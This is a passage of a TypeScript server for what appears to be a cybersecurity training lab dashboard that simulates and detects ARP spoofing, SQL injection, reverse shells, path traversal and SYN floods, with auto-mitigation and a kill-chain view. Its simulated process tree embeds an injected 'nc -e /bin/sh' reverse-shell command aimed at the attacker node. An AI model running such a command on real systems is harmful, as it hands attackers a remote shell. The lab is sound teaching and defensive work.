import express, { Request, Response } from 'express';
import http from 'http';
import { Server as SocketIOServer } from 'socket.io';
import cors from 'cors';
import path from 'path';
import { config, lanConfigManager } from './config';
import { RingBuffer } from './ring-buffer';
import { LanHeartbeatService } from './lan-heartbeat';
import { DetectionRulesEngine } from './detection-rules';
import type { LanConfigPatch } from './lan-config';
import type {
  TelemetryLog,
  ArpCacheEntry,
  SniffedPacket,
  NetworkAttackState,
  ProcessTreeNode,
  L7SecurityAlert,
  OsAndL7AttackState,
  KillChainStageId,
  KillChainStageStatus,
  KillChainProgressState,
  LabResetSummary,
  CapturedPacketEvent,
  DetectionRuleHitEvent,
  IpBlockEnforcementLayer,
} from '@shared/schemas';
import type { AttackEvent } from '@shared/schemas/attack-event';
import { readFileSync } from 'node:fs';
import Ajv from 'ajv';
import { TargetDefense, isDefenseSubFlag, isDefenseLayerId } from './defense';
import { MixCampaignTracker, MixValidationError } from './mix-campaign';
import { MultiLayerCorrelationEngine } from './correlation-engine';
import { EdgeCaseRunner } from './edge-case-runner';

const app = express();
const server = http.createServer(app);

// Cấu hình Socket.io với CORS linh hoạt
const io = new SocketIOServer(server, {
  cors: {
    origin: '*',
    methods: ['GET', 'POST'],
  },
});

// Middleware
app.use(cors());
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true }));

// Khởi tạo Ring Buffer tối đa 300 phần tử trong RAM
const telemetryBuffer = new RingBuffer<TelemetryLog>(config.maxBufferSize);

// Trạng thái hệ thống và sockets thời gian thực
const initialLanEndpoints = lanConfigManager.getConfig().endpoints;
const defense = new TargetDefense(initialLanEndpoints.target_app_url, {
  targetAgentUrl: initialLanEndpoints.target_agent_url,
  attackerUrl: initialLanEndpoints.attacker_url,
  whitelistIps: initialLanEndpoints.whitelist_ips,
});
const detectionEngine = new DetectionRulesEngine({ maxPackets: 300, maxHits: 200 });
const mixCampaign = new MixCampaignTracker();
const correlationEngine = new MultiLayerCorrelationEngine({ windowMs: 25_000 });
const pendingEscalationIps = new Set<string>();
let correlationDirty = false;

detectionEngine.setRuleSignalListener((signal) => {
  if (isResettingLab) return;
  const rec = correlationEngine.recordSignal({
    source_ip: signal.source_ip,
    rule_id: signal.rule_id,
    timestamp: signal.timestamp,
  });
  if (rec.changed) {
    correlationDirty = true;
  }
  if (rec.shouldEscalate && rec.incident) {
    pendingEscalationIps.add(rec.incident.source_ip);
  }
});

function broadcastMixCampaign() {
  io.emit('MIX_CAMPAIGN_UPDATE', {
    mix_campaign: mixCampaign.getState(),
  });
}

function broadcastCorrelation() {
  io.emit('CORRELATION_UPDATE', {
    incidents: correlationEngine.getIncidents(),
    summary: correlationEngine.getSummary(),
  });
}

/**
 * CORR-02 & CORR-06: Tự động leo thang chặn mạnh ở tầng L1 (BOTH / CORR-MULTI-L1) khi một IP
 * tấn công >= 2 lớp trong cửa sổ trượt 25s, tôn trọng tuyệt đối Monitor Whitelist.
 */
async function flushCorrelationEscalations(): Promise<void> {
  const startEpoch = labResetEpoch;
  if (isResettingLab) {
    pendingEscalationIps.clear();
    correlationDirty = false;
    return;
  }

  const ipsToProcess = [...pendingEscalationIps];
  pendingEscalationIps.clear();
  let shieldChanged = false;
  let autoMitChanged = false;

  if (ipsToProcess.length > 0) {
    const autoState = defense.getAutoMitigationState();
    const incidents = correlationEngine.getIncidents();

    for (const sourceIp of ipsToProcess) {
      if (isResettingLab || startEpoch !== labResetEpoch) return;
      const incident = incidents.find((inc) => inc.source_ip === sourceIp);
      if (!incident) continue;

      if (defense.isWhitelisted(sourceIp)) {
        let l1EnabledNow = false;
        if (autoState.enabled && autoState.auto_enable_shield && !defense.l1Network) {
          await defense.setLayerAndSync('l1', true);
          if (isResettingLab || startEpoch !== labResetEpoch) return;
          applyLayerSideEffects('l1', true);
          l1EnabledNow = true;
          shieldChanged = true;
        }
        correlationEngine.markWhitelistProtected(sourceIp, {
          l1ShieldEnabled: l1EnabledNow || defense.l1Network,
        });
        correlationDirty = true;
        continue;
      }

      if (!autoState.enabled) {
        continue;
      }

      let l1EnabledNow = false;
      if (autoState.auto_enable_shield && !defense.l1Network) {
        await defense.setLayerAndSync('l1', true);
        if (isResettingLab || startEpoch !== labResetEpoch) return;
        applyLayerSideEffects('l1', true);
        l1EnabledNow = true;
        shieldChanged = true;
      }

      if (autoState.auto_block_ip) {
        try {
          const res = await defense.blockIp({
            ip: sourceIp,
            reason: `Multi-layer coordinated attack (${incident.layers.join(' + ')}, risk=${incident.risk_score}/100)`,
            source: 'AUTO_RULE',
            enforcement: 'BOTH',
            rule_id: 'CORR-MULTI-L1',
          });
          if (isResettingLab || startEpoch !== labResetEpoch) return;
          correlationEngine.markEscalated(sourceIp, {
            enforcement: res.entry.enforcement,
            l1ShieldEnabled: l1EnabledNow || defense.l1Network,
          });
          autoMitChanged = true;
          correlationDirty = true;
        } catch {
          // Bỏ qua nếu IP thuộc whitelist hoặc không hợp lệ
        }
      } else if (autoState.auto_enable_shield && (l1EnabledNow || defense.l1Network)) {
        correlationEngine.markEscalated(sourceIp, {
          enforcement: 'L1_IPTABLES',
          l1ShieldEnabled: true,
        });
        correlationDirty = true;
      }
    }
  }

  if (isResettingLab || startEpoch !== labResetEpoch) return;
  if (shieldChanged) broadcastDefense();
  if (autoMitChanged) broadcastAutoMitigation();
  if (correlationDirty) {
    correlationDirty = false;
    broadcastCorrelation();
  }
}

const edgeCaseRunner = new EdgeCaseRunner({
  getBaseUrl: () => {
    const addr = server.address();
    if (addr && typeof addr === 'object') {
      return `http://127.0.0.1:${addr.port}`;
    }
    return `http://127.0.0.1:${config.port}`;
  },
  getNodes: () => config.nodes,
  resetLocalLabForTest: async () => {
    await defense.setAutoMitigation({
      enabled: false,
      auto_block_ip: true,
      auto_enable_shield: true,
    });
    await Promise.all([
      defense.setLayerAndSync('l1', false),
      defense.setLayerAndSync('l2', false),
      defense.change(false).catch(() => undefined),
    ]);
    await defense.clearBlocklist();
    clearLocalTelemetryState();
    socketMetrics.source = 'simulated';
    broadcastDefense();
    broadcastAutoMitigation();
    broadcastMixCampaign();
    broadcastCorrelation();
  },
});

function broadcastAutoMitigation() {
  io.emit('AUTO_MITIGATION_UPDATE', {
    auto_mitigation: defense.getAutoMitigationState(),
  });
}

interface ProcessRuleHitsResult {
  anyTriggered: boolean;
  shieldChanged: boolean;
  enabledShields: Set<'l1' | 'l2' | 'l3'>;
  blockedIps: Set<string>;
}

async function processRuleHitsWithAutoMitigation(
  hits: DetectionRuleHitEvent[],
): Promise<ProcessRuleHitsResult> {
  const startEpoch = labResetEpoch;
  const result: ProcessRuleHitsResult = {
    anyTriggered: false,
    shieldChanged: false,
    enabledShields: new Set(),
    blockedIps: new Set(),
  };
  if (!hits.length || isResettingLab) return result;
  for (const hit of hits) {
    if (isResettingLab || startEpoch !== labResetEpoch) return result;
    const prevMitigation = hit.mitigation_applied;
    const rule = detectionEngine.getRule(hit.rule_id);
    const outcome = await defense.handleRuleHitAutoMitigation(hit, rule);
    if (isResettingLab || startEpoch !== labResetEpoch) return result;
    if (outcome.triggered) {
      result.anyTriggered = true;
      if (outcome.blocked_ip) {
        result.blockedIps.add(outcome.blocked_ip);
      }
      detectionEngine.markHitMitigated(hit, prevMitigation);
      const newlyEnabledShields =
        Array.isArray(outcome.shields_enabled) && outcome.shields_enabled.length > 0
          ? outcome.shields_enabled
          : outcome.shield_enabled
            ? [outcome.shield_enabled]
            : [];

      for (const layer of newlyEnabledShields) {
        if (layer === 'l1' || layer === 'l2') {
          applyLayerSideEffects(layer, true);
          result.shieldChanged = true;
          result.enabledShields.add(layer);
        } else if (layer === 'l3') {
          if (osL7State.reverse_shell.active && osL7State.reverse_shell.kind !== 'ssh_chain') {
            osL7State.pstree = createCleanProcessTree();
            osL7State.suspicious_processes = [];
            osL7State.reverse_shell = {
              ...osL7State.reverse_shell,
              active: false,
              spawned_at: null,
              shell_cmd: null,
              pid: null,
            };
            osL7State.fd_metrics.process_count = countTreeProcesses(osL7State.pstree);
            osL7State.last_updated = new Date().toISOString();
            io.emit('OS_L7_STATE_UPDATE', {
              os_l7_state: osL7State,
              metrics: socketMetrics,
            });
          }
          result.shieldChanged = true;
          result.enabledShields.add('l3');
        }
      }
    }
  }
  if (isResettingLab || startEpoch !== labResetEpoch) return result;
  io.emit('RULE_HIT_UPDATE', {
    hits,
    rule_stats: detectionEngine.getRuleStats(),
  });
  if (result.shieldChanged) {
    broadcastDefense();
  }
  if (result.anyTriggered) {
    broadcastAutoMitigation();
  }
  return result;
}
const lanHeartbeat = new LanHeartbeatService(
  lanConfigManager,
  () => io.engine.clientsCount,
  (snapshot) => {
    io.emit('LAN_HEARTBEAT_UPDATE', snapshot);
  },
);
const attackEvents = new Map<string, AttackEvent>();

// Theo dõi phiên S3 (FD Exhaustion) đang chạy để tránh packet sniffer cổng 22 kích hoạt nhầm L1-SSH-001
const activeS3Runs = new Map<string, number>();
const activeS1Runs = new Map<string, number>();
let lastS3EndedAtMs = 0;
const S3_RUN_TTL_MS = 60_000;
// EC-S1-01: Giảm grace window xuống 1500ms để S1 chạy ngay sau S3 không bị nuốt gói SSH đầu
const S3_SSH_SUPPRESS_GRACE_MS = 1_500;

function pruneActiveRuns(runs: Map<string, number>, nowMs: number) {
  for (const [runId, ts] of runs.entries()) {
    if (nowMs - ts > S3_RUN_TTL_MS) {
      runs.delete(runId);
    }
  }
}

function isS3SuppressingSshPackets(nowMs: number = Date.now()): boolean {
  pruneActiveRuns(activeS1Runs, nowMs);
  if (activeS1Runs.size > 0) return false;
  pruneActiveRuns(activeS3Runs, nowMs);
  if (activeS3Runs.size > 0) return true;
  return lastS3EndedAtMs > 0 && nowMs - lastS3EndedAtMs <= S3_SSH_SUPPRESS_GRACE_MS;
}

function resetScenarioRunTrackers() {
  activeS3Runs.clear();
  activeS1Runs.clear();
  lastS3EndedAtMs = 0;
}
const validateAttack = new Ajv({ strict: false }).compile<AttackEvent>(JSON.parse(readFileSync(config.attackSchema, 'utf8')));
const socketMetrics = {
  source: 'simulated' as 'simulated' | 'host_agent',
  established: 12,
  syn_recv: 0,
  time_wait: 4,
  last_updated: new Date().toISOString(),
};

// ==========================================
// W3-T1: L2/L4 NETWORK ATTACK STATE (ARP, MITM, SYN, RST)
// ==========================================
const DEFAULT_MACS = {
  client: '02:42:ac:14:00:0a',
  target: '02:42:ac:14:00:14',
  attacker: '02:42:ac:14:00:42',
};

// Lưu MAC thật học được từ /proc/net/arp (arp_neighbors) hoặc ARP tự khai báo hợp lệ của từng node,
// tránh so sánh lệch với DEFAULT_MACS giả của subnet cũ khi chạy Docker hoặc 3 máy LAN thật.
const learnedMacByIp = new Map<string, string>();

function normalizeUnicastMac(raw: unknown): string | null {
  if (typeof raw !== 'string') return null;
  const mac = raw.trim().toLowerCase();
  if (!/^([0-9a-f]{2}:){5}[0-9a-f]{2}$/.test(mac)) return null;
  if (mac === '00:00:00:00:00:00' || mac === 'ff:ff:ff:ff:ff:ff') return null;
  const firstOctet = parseInt(mac.slice(0, 2), 16);
  if ((firstOctet & 1) === 1) return null; // bỏ qua multicast/broadcast MAC
  return mac;
}

function getBaselineMac(ip: string, fallback: string): string {
  return learnedMacByIp.get(ip) || fallback;
}

function learnNodeBaselineMac(
  ip: string,
  rawMac: unknown,
  iface?: string,
  nowIso: string = new Date().toISOString(),
): boolean {
  const mac = normalizeUnicastMac(rawMac);
  if (!ip || !mac) return false;
  if (networkState.mitm_active) return false;

  const knownIps = new Set([config.nodes.client, config.nodes.target, config.nodes.attacker]);
  if (!knownIps.has(ip)) return false;

  // Chỉ học baseline MAC lần đầu cho mỗi IP để không bao giờ bị ghi đè trong lúc đang bị tấn công
  if (learnedMacByIp.has(ip)) return false;

  // Không nhận MAC trùng với MAC đã học của một node khác
  for (const [otherIp, otherMac] of learnedMacByIp.entries()) {
    if (otherIp !== ip && otherMac === mac) return false;
  }

  const idx = networkState.arp_table.findIndex((entry) => entry.ip === ip);
  if (idx < 0 || networkState.arp_table[idx].spoofed) return false;

  learnedMacByIp.set(ip, mac);
  networkState.arp_table[idx] = {
    ...networkState.arp_table[idx],
    mac,
    expected_mac: mac,
    iface: typeof iface === 'string' && iface.trim() ? iface.trim() : networkState.arp_table[idx].iface,
    spoofed: false,
    updated_at: nowIso,
  };
  networkState.last_updated = nowIso;
  return true;
}

function syncRealMacBaselinesFromNeighbors(neighbors: unknown, nowIso: string): boolean {
  if (!Array.isArray(neighbors) || networkState.mitm_active) return false;
  let changed = false;
  for (const row of neighbors) {
    if (!row || typeof row !== 'object') continue;
    const item = row as { ip?: unknown; mac?: unknown; iface?: unknown };
    if (typeof item.ip !== 'string') continue;
    if (learnNodeBaselineMac(item.ip.trim(), item.mac, typeof item.iface === 'string' ? item.iface : undefined, nowIso)) {
      changed = true;
    }
  }
  return changed;
}

function createCleanArpTable(): ArpCacheEntry[] {
  const now = new Date().toISOString();
  const clientMac = getBaselineMac(config.nodes.client, DEFAULT_MACS.client);
  const targetMac = getBaselineMac(config.nodes.target, DEFAULT_MACS.target);
  const attackerMac = getBaselineMac(config.nodes.attacker, DEFAULT_MACS.attacker);
  return [
    {
      ip: config.nodes.client,
      mac: clientMac,
      expected_mac: clientMac,
      iface: 'eth0',
      role: 'CLIENT',
      spoofed: false,
      updated_at: now,
    },
    {
      ip: config.nodes.target,
      mac: targetMac,
      expected_mac: targetMac,
      iface: 'eth0',
      role: 'TARGET_SERVER',
      spoofed: false,
      updated_at: now,
    },
    {
      ip: config.nodes.attacker,
      mac: attackerMac,
      expected_mac: attackerMac,
      iface: 'eth0',
      role: 'HACKER',
      spoofed: false,
      updated_at: now,
    },
  ];
}

const SYN_HISTORY_LENGTH = 16;

const networkState: NetworkAttackState = {
  mitm_active: false,
  arp_table: createCleanArpTable(),
  sniffed_packets: [],
  syn_history: Array(SYN_HISTORY_LENGTH).fill(0),
  syn_pps: 0,
  syn_pps_history: Array(SYN_HISTORY_LENGTH).fill(0),
  syn_dropped_pps: 0,
  syn_dropped_total: 0,
  last_updated: new Date().toISOString(),
};

let synPpsBucketSec: number | null = null;
let synPpsBucketCount = 0;
let synDroppedBucketCount = 0;
let lastSynPacketAtMs = 0;

function recordSynHistory(value: number) {
  networkState.syn_history.push(value);
  if (networkState.syn_history.length > SYN_HISTORY_LENGTH) {
    networkState.syn_history.shift();
  }
  networkState.last_updated = new Date().toISOString();
}

function advanceSynPpsBucketsTo(targetSec: number): boolean {
  if (synPpsBucketSec === null) {
    synPpsBucketSec = targetSec;
    synPpsBucketCount = 0;
    synDroppedBucketCount = 0;
    return false;
  }
  const delta = targetSec - synPpsBucketSec;
  if (delta <= 0) return false;

  const history = networkState.syn_pps_history!;
  const steps = Math.min(delta, SYN_HISTORY_LENGTH);
  for (let i = 0; i < steps; i++) {
    history.push(0);
    if (history.length > SYN_HISTORY_LENGTH) {
      history.shift();
    }
  }
  synPpsBucketSec = targetSec;
  synPpsBucketCount = 0;
  synDroppedBucketCount = 0;
  networkState.syn_pps = 0;
  networkState.syn_dropped_pps = 0;
  networkState.last_updated = new Date().toISOString();
  return true;
}

function recordCapturedSynPackets(totalSyn: number, droppedSyn: number, nowMs: number = Date.now()) {
  if (totalSyn <= 0) return;
  const sec = Math.floor(nowMs / 1000);
  if (synPpsBucketSec === null) {
    synPpsBucketSec = sec;
    synPpsBucketCount = 0;
    synDroppedBucketCount = 0;
  } else if (sec > synPpsBucketSec) {
    advanceSynPpsBucketsTo(sec);
  }
  const history = networkState.syn_pps_history!;
  const lag = synPpsBucketSec - sec;
  if (lag === 0) {
    synPpsBucketCount += totalSyn;
    synDroppedBucketCount += droppedSyn;
    history[history.length - 1] = synPpsBucketCount;
    networkState.syn_pps = synPpsBucketCount;
    networkState.syn_dropped_pps = synDroppedBucketCount;
  } else if (lag > 0 && lag < SYN_HISTORY_LENGTH) {
    // Late-arriving packet batch from a previous second: place it in its true capture-time bucket
    // instead of inflating the current second's PPS (fixes pps=50 -> peak=56 spillover).
    const idx = history.length - 1 - lag;
    history[idx] = (history[idx] || 0) + totalSyn;
  }
  lastSynPacketAtMs = Math.max(lastSynPacketAtMs, nowMs);
  networkState.syn_dropped_total = (networkState.syn_dropped_total || 0) + droppedSyn;
  networkState.last_updated = new Date().toISOString();
}

function poisonArpCache(hackerMac: string = getBaselineMac(config.nodes.attacker, DEFAULT_MACS.attacker)) {
  const now = new Date().toISOString();
  networkState.mitm_active = true;
  networkState.arp_table = networkState.arp_table.map((entry) => {
    if (entry.role === 'TARGET_SERVER' || entry.role === 'CLIENT') {
      return {
        ...entry,
        mac: hackerMac,
        spoofed: true,
        updated_at: now,
      };
    }
    return { ...entry, updated_at: now };
  });
  networkState.last_updated = now;
}

function resetNetworkState() {
  networkState.mitm_active = false;
  networkState.arp_table = createCleanArpTable();
  networkState.sniffed_packets = [];
  networkState.syn_history = Array(SYN_HISTORY_LENGTH).fill(0);
  networkState.syn_pps = 0;
  networkState.syn_pps_history = Array(SYN_HISTORY_LENGTH).fill(0);
  networkState.syn_dropped_pps = 0;
  networkState.syn_dropped_total = 0;
  synPpsBucketSec = null;
  synPpsBucketCount = 0;
  synDroppedBucketCount = 0;
  lastSynPacketAtMs = 0;
  networkState.last_updated = new Date().toISOString();
}

// ==========================================
// W4-T1: OS & L7 ATTACK STATE (PSTREE, REVERSE SHELL, LSOF FD GAUGE, SQLI/BRUTE-FORCE ALERTS)
// ==========================================
function createCleanProcessTree(): ProcessTreeNode[] {
  return [
    {
      pid: 1,
      name: 'python3',
      cmd: 'python3 /app/target-entrypoint.py',
      user: 'root',
      suspicious: false,
      children: [
        {
          pid: 18,
          name: 'sshd',
          cmd: '/usr/sbin/sshd -D -e',
          user: 'root',
          suspicious: false,
          children: [],
        },
        {
          pid: 24,
          name: 'node',
          cmd: 'node dist/main.js (Target Server :8000)',
          user: 'node',
          suspicious: false,
          children: [
            {
              pid: 31,
              name: 'sqlite3-worker',
              cmd: 'sqlite3 /data/target.sqlite',
              user: 'node',
              suspicious: false,
            },
          ],
        },
      ],
    },
  ];
}

function createCleanOsL7State(): OsAndL7AttackState {
  return {
    pstree: createCleanProcessTree(),
    suspicious_processes: [],
    reverse_shell: {
      active: false,
      spawned_at: null,
      shell_cmd: null,
      server_ip: config.nodes.target,
      hacker_ip: config.nodes.attacker,
      hacker_port: 4444,
      pid: null,
    },
    fd_metrics: {
      open_fds: 42,
      max_fds: 1024,
      peak_fds: 42,
      status: 'NORMAL',
      suspicious_files: [],
      process_count: 4,
    },
    l7_alerts: [],
    l7_counters: {
      sqli_count: 0,
      brute_force_count: 0,
      cmd_injection_count: 0,
      path_traversal_count: 0,
      heavy_dos_count: 0,
    },
    last_updated: new Date().toISOString(),
  };
}

let osL7State: OsAndL7AttackState = createCleanOsL7State();
let bruteForceAttemptsTracker = 0;

function resetOsL7State() {
  osL7State = createCleanOsL7State();
  bruteForceAttemptsTracker = 0;
}

// ==========================================
// W6-ALL & W6-T1: KILL CHAIN 5-STAGE LIVE ORCHESTRATION STATE
// ==========================================
function createCleanKillChainState(): KillChainProgressState {
  const now = new Date().toISOString();
  return {
    active: false,
    current_stage: null,
    stages: [
      {
        stage: 1,
        code: 'RECON_MITM',
        title: '① Recon & ARP MitM',
        layer: 'L2_NETWORK',
        state: 'IDLE',
        blocked_by: null,
        summary: 'ARP Cache Poisoning & HTTP Credential Sniffing (TV2)',
        executed_at: null,
      },
      {
        stage: 2,
        code: 'L7_AUTH_BYPASS',
        title: '② L7 SQLi & Brute-Force',
        layer: 'L7_APP',
        state: 'IDLE',
        blocked_by: null,
        summary: 'Low-rate 1 req/s Firewall Bypass & SQLi Admin Login (TV3)',
        executed_at: null,
      },
      {
        stage: 3,
        code: 'OS_REVERSE_SHELL',
        title: '③ OS Reverse Shell',
        layer: 'OS_KERNEL',
        state: 'IDLE',
        blocked_by: null,
        summary: 'Command Injection -> /bin/sh -> nc Reverse Shell :4444 (TV2+TV3)',
        executed_at: null,
      },
      {
        stage: 4,
        code: 'DATA_EXFILTRATION',
        title: '④ Data Exfiltration',
        layer: 'L7_APP',
        state: 'IDLE',
        blocked_by: null,
        summary: 'Path Traversal (/etc/passwd) & Confidential Blueprint Leak (TV2+TV3)',
        executed_at: null,
      },
      {
        stage: 5,
        code: 'SYN_FD_IMPACT',
        title: '⑤ SYN Flood & FD/RST Impact',
        layer: 'L4_OS_IMPACT',
        state: 'IDLE',
        blocked_by: null,
        summary: 'TCP SYN Flood Backlog Overflow + lsof FD Exhaustion + TCP RST (TV2)',
        executed_at: null,
      },
    ],
    last_updated: now,
  };
}

let killChainState: KillChainProgressState = createCleanKillChainState();

function resetKillChainState() {
  killChainState = createCleanKillChainState();
}

function updateKillChainStageFromTag(tag: string, blocked: boolean, blockedByLabel: string | null, customSummary?: string) {
  let stageNum: KillChainStageId | null = null;
  if (tag === 'ARP_SPOOF') stageNum = 1;
  else if (tag === 'SQL_INJECTION' || tag === 'BRUTE_FORCE') stageNum = 2;
  else if (tag === 'COMMAND_INJECTION' || tag === 'REVERSE_SHELL') stageNum = 3;
  else if (tag === 'PATH_TRAVERSAL' || tag === 'DATA_EXFILTRATION') stageNum = 4;
  else if (tag === 'SYN_FLOOD' || tag === 'FD_EXHAUSTION' || tag === 'HEAVY_DOS') stageNum = 5;

  if (!stageNum) return;

  const now = new Date().toISOString();
  killChainState.active = true;
  killChainState.current_stage = stageNum;
  killChainState.last_updated = now;
  const item = killChainState.stages.find((s) => s.stage === stageNum);
  if (item) {
    item.state = blocked ? 'BLOCKED' : 'COMPROMISED';
    item.blocked_by = blocked ? blockedByLabel : null;
    item.last_tag = tag;
    if (customSummary) item.summary = customSummary;
    item.executed_at = now;
  }
}

function computeFdStatus(openFds: number, maxFds: number): 'NORMAL' | 'WARNING' | 'EXHAUSTED' {
  const ratio = maxFds > 0 ? openFds / maxFds : 0;
  if (ratio >= 0.85) return 'EXHAUSTED';
  if (ratio >= 0.55) return 'WARNING';
  return 'NORMAL';
}

function updateFdMetrics(openFds: number, maxFds?: number, extraFile?: string) {
  if (typeof maxFds === 'number' && Number.isFinite(maxFds) && maxFds > 0) {
    osL7State.fd_metrics.max_fds = Math.round(maxFds);
  } else if (!Number.isFinite(osL7State.fd_metrics.max_fds) || osL7State.fd_metrics.max_fds <= 0) {
    osL7State.fd_metrics.max_fds = defense.l2Os ? 512 : 1024;
  }
  const safeOpen = Number.isFinite(openFds) ? openFds : osL7State.fd_metrics.open_fds;
  const clamped = Math.max(12, Math.min(osL7State.fd_metrics.max_fds, Math.round(safeOpen)));
  osL7State.fd_metrics.open_fds = clamped;
  if (clamped > osL7State.fd_metrics.peak_fds) {
    osL7State.fd_metrics.peak_fds = clamped;
  }
  osL7State.fd_metrics.status = computeFdStatus(clamped, osL7State.fd_metrics.max_fds);
  if (extraFile && !osL7State.fd_metrics.suspicious_files.includes(extraFile)) {
    osL7State.fd_metrics.suspicious_files.push(extraFile);
    if (osL7State.fd_metrics.suspicious_files.length > 8) {
      osL7State.fd_metrics.suspicious_files.shift();
    }
  }
  osL7State.last_updated = new Date().toISOString();
}

function countTreeProcesses(nodes: ProcessTreeNode[]): number {
  let count = 0;
  for (const n of nodes) {
    count += 1;
    if (Array.isArray(n.children)) {
      count += countTreeProcesses(n.children);
    }
  }
  return count;
}

function mergeArpTable(existing: ArpCacheEntry[], incoming: ArpCacheEntry[]): ArpCacheEntry[] {
  const byIp = new Map<string, ArpCacheEntry>();
  for (const entry of existing) {
    if (entry && entry.ip) byIp.set(entry.ip, entry);
  }
  for (const entry of incoming) {
    if (entry && entry.ip) byIp.set(entry.ip, entry);
  }
  return Array.from(byIp.values());
}

function spawnReverseShellInTree(
  shellCmd?: string,
  hackerPort = 4444,
  kind: 'reverse_shell' | 'ssh_chain' = 'reverse_shell',
) {
  const now = new Date().toISOString();
  const isSshChain = kind === 'ssh_chain';
  const effectivePort = isSshChain ? (hackerPort === 4444 ? 22 : hackerPort) : hackerPort;
  const cmdStr =
    shellCmd ||
    (isSshChain
      ? 'ssh_chain -> remote command execution'
      : `nc -e /bin/sh ${config.nodes.attacker} ${effectivePort}`);
  const shPid = 412;
  const ncPid = 413;

  const cleanTree = createCleanProcessTree();
  const rootNode = cleanTree[0];

  if (isSshChain) {
    if (socketMetrics.source !== 'host_agent') {
      const sshdProc = rootNode?.children?.find((c) => c.name === 'sshd');
      const targetParent = sshdProc || rootNode;
      if (targetParent) {
        targetParent.children = [
          ...(targetParent.children || []),
          {
            pid: shPid,
            name: 'sshd',
            cmd: `sshd: lab-user@${config.nodes.attacker}`,
            user: '1001',
            suspicious: true,
            children: [
              {
                pid: ncPid,
                name: 'python3',
                cmd: cmdStr,
                user: '1001',
                suspicious: true,
              },
            ],
          },
        ];
      }
      osL7State.pstree = cleanTree;
    }
    osL7State.suspicious_processes = [`sshd: lab-user@${config.nodes.attacker}`, cmdStr];
  } else {
    const nodeServerProc = rootNode?.children?.find((c) => c.name === 'node');
    if (nodeServerProc) {
      nodeServerProc.children = [
        ...(nodeServerProc.children || []),
        {
          pid: shPid,
          name: '/bin/sh',
          cmd: `/bin/sh -c "ping -c 1 127.0.0.1; ${cmdStr}"`,
          user: 'node',
          suspicious: true,
          children: [
            {
              pid: ncPid,
              name: 'nc',
              cmd: cmdStr,
              user: 'node',
              suspicious: true,
              children: [
                {
                  pid: 414,
                  name: '/bin/sh',
                  cmd: '/bin/sh -i (interactive reverse shell)',
                  user: 'node',
                  suspicious: true,
                },
              ],
            },
          ],
        },
      ];
    }
    osL7State.pstree = cleanTree;
    osL7State.suspicious_processes = ['/bin/sh -c', cmdStr, '/bin/sh -i'];
  }

  osL7State.reverse_shell = {
    active: true,
    kind,
    spawned_at: now,
    shell_cmd: cmdStr,
    server_ip: config.nodes.target,
    hacker_ip: config.nodes.attacker,
    hacker_port: effectivePort,
    pid: ncPid,
  };
  osL7State.fd_metrics.process_count = countTreeProcesses(osL7State.pstree);
  const shellSocketNote = isSshChain
    ? `socket:[ssh-chain :${effectivePort} <- ${config.nodes.attacker}]`
    : `socket:[reverse-shell -> ${config.nodes.attacker}:${effectivePort}]`;
  if (isSshChain && socketMetrics.source === 'host_agent') {
    if (!osL7State.fd_metrics.suspicious_files.includes(shellSocketNote)) {
      osL7State.fd_metrics.suspicious_files.push(shellSocketNote);
      if (osL7State.fd_metrics.suspicious_files.length > 8) {
        osL7State.fd_metrics.suspicious_files.shift();
      }
    }
  } else {
    updateFdMetrics(
      Math.max(osL7State.fd_metrics.open_fds + 18, 76),
      undefined,
      shellSocketNote,
    );
  }
  osL7State.last_updated = now;
}

function appendL7Alert(alert: Omit<L7SecurityAlert, 'id' | 'timestamp'> & { id?: string; timestamp?: string }) {
  const entry: L7SecurityAlert = {
    id: alert.id || `l7-${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
    timestamp: alert.timestamp || new Date().toISOString(),
    category: alert.category,
    severity: alert.severity,
    client_ip: alert.client_ip,
    endpoint: alert.endpoint,
    payload_preview: alert.payload_preview,
    status_code: alert.status_code,
    blocked: alert.blocked,
    attempts_count: alert.attempts_count,
    rate_rps: alert.rate_rps,
    ...(alert.post_exploit ? { post_exploit: true } : {}),
    ...(alert.proof_stage ? { proof_stage: alert.proof_stage } : {}),
  };
  osL7State.l7_alerts.push(entry);
  if (osL7State.l7_alerts.length > 50) {
    osL7State.l7_alerts.shift();
  }
  osL7State.last_updated = entry.timestamp;
  return entry;
}

function updateOsAndL7FromLog(log: TelemetryLog, options?: { autoMitigatedL3?: boolean }) {
  const tag = log.attack_tag || 'NORMAL';
  const summary = typeof log.payload_summary === 'object' && log.payload_summary !== null
    ? (log.payload_summary as Record<string, unknown>)
    : {};
  const body = typeof summary.body_preview === 'object' && summary.body_preview !== null
    ? (summary.body_preview as Record<string, unknown>)
    : {};
  const query = typeof summary.query === 'object' && summary.query !== null
    ? (summary.query as Record<string, unknown>)
    : {};
  const isBlocked =
    log.defense_action === 'blocked' ||
    log.defense_action === 'sanitized' ||
    log.defense_action === 'rate_limited' ||
    log.status_code === 400 ||
    log.status_code === 401 ||
    log.status_code === 403 ||
    log.status_code === 429;
  const ts = typeof log.timestamp === 'string' ? log.timestamp : new Date().toISOString();

  const offendingPayload =
    typeof log.rule_match?.offending_payload === 'string' && log.rule_match.offending_payload.trim()
      ? log.rule_match.offending_payload.trim()
      : null;

  if (tag === 'SQL_INJECTION') {
    osL7State.l7_counters.sqli_count += 1;
    const meta =
      log.metadata && typeof log.metadata === 'object'
        ? (log.metadata as Record<string, unknown>)
        : {};
    const isPostExploit = meta.post_exploit === true;
    const proofStage = typeof meta.proof_stage === 'string' ? meta.proof_stage : undefined;
    const compromisedUser =
      typeof meta.compromised_user === 'string' && meta.compromised_user.trim()
        ? meta.compromised_user.trim()
        : '';
    const compromisedRole =
      typeof meta.compromised_role === 'string' && meta.compromised_role.trim()
        ? meta.compromised_role.trim()
        : '';

    if (isPostExploit) {
      const proofPreview =
        proofStage === 'ADMIN_VAULT_FILE_DOWNLOADED'
          ? `POST-EXPLOIT · ENV FILE (lab-db-mock.env) downloaded as ${compromisedUser || 'admin'} (${compromisedRole || 'admin'})`
          : proofStage === 'ADMIN_VAULT_EXFILTRATED'
            ? `POST-EXPLOIT · ADMIN VAULT exfiltrated as ${compromisedUser || 'admin'} (${compromisedRole || 'admin'})`
            : `POST-EXPLOIT · ADMIN PROFILE verified as ${compromisedUser || 'admin'} (${compromisedRole || 'admin'})`;
      appendL7Alert({
        timestamp: ts,
        category: 'SQL_INJECTION',
        severity: 'CRITICAL',
        client_ip: log.client_ip,
        endpoint: log.endpoint,
        payload_preview: proofPreview,
        status_code: log.status_code,
        blocked: false,
        post_exploit: true,
        proof_stage: proofStage,
      });
    } else {
      const rawUser =
